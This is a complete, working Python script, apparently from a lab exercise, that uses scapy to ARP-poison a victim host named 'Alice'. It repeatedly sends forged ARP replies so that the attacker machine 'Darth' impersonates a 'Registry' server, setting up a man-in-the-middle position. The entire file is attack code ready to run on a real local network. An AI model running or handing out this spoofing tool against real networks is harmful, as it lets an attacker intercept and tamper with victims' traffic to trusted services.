import os
import time
import typer
from scapy.all import *
from rich.console import Console

console = Console()


def resolve_mac(ip: str, iface: str) -> str:
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                 iface=iface, timeout=2, verbose=0)
    if not ans:
        console.print(f"[red]ERROR:[/red] could not resolve MAC for {ip}")
        raise SystemExit(1)
    return ans[0][1].hwsrc


def poison_loop(alice_ip, alice_mac, registry_ip, darth_mac, iface, interval):
    poison = (
        Ether(src=darth_mac, dst=alice_mac)
        / ARP(op=2, hwsrc=darth_mac, psrc=registry_ip,
              hwdst=alice_mac, pdst=alice_ip)
    )
    while True:
        sendp(poison, iface=iface, verbose=0)
        time.sleep(interval)


def main(
    alice_ip:    str   = typer.Option("10.0.0.10", help="Alice IP address"),
    registry_ip: str   = typer.Option("10.0.0.5",  help="Registry IP to impersonate"),
    iface:       str   = typer.Option("eth0",       help="Network interface"),
    interval:    float = typer.Option(0.5,          help="Seconds between ARP packets"),
):
    console.print("Resolving Alice's MAC...")
    alice_mac = resolve_mac(alice_ip, iface)
    darth_mac = get_if_hwaddr(iface)

    console.print(f"  Alice    {alice_ip} → {alice_mac}")
    console.print(f"  Registry {registry_ip} (impersonated)")
    console.print(f"  Darth    (me) → {darth_mac}")

    console.print(f"\n[red]ARP poisoning started[/red]")
    console.print(f"  Alice ← told Darth ({darth_mac}) is Registry ({registry_ip})")
    console.print("[yellow]Ctrl+C to stop[/yellow]\n")

    try:
        poison_loop(alice_ip, alice_mac, registry_ip, darth_mac, iface, interval)
    except KeyboardInterrupt:
        console.print("\n[yellow]Stopped.[/yellow]")


if __name__ == "__main__":
    typer.run(main)
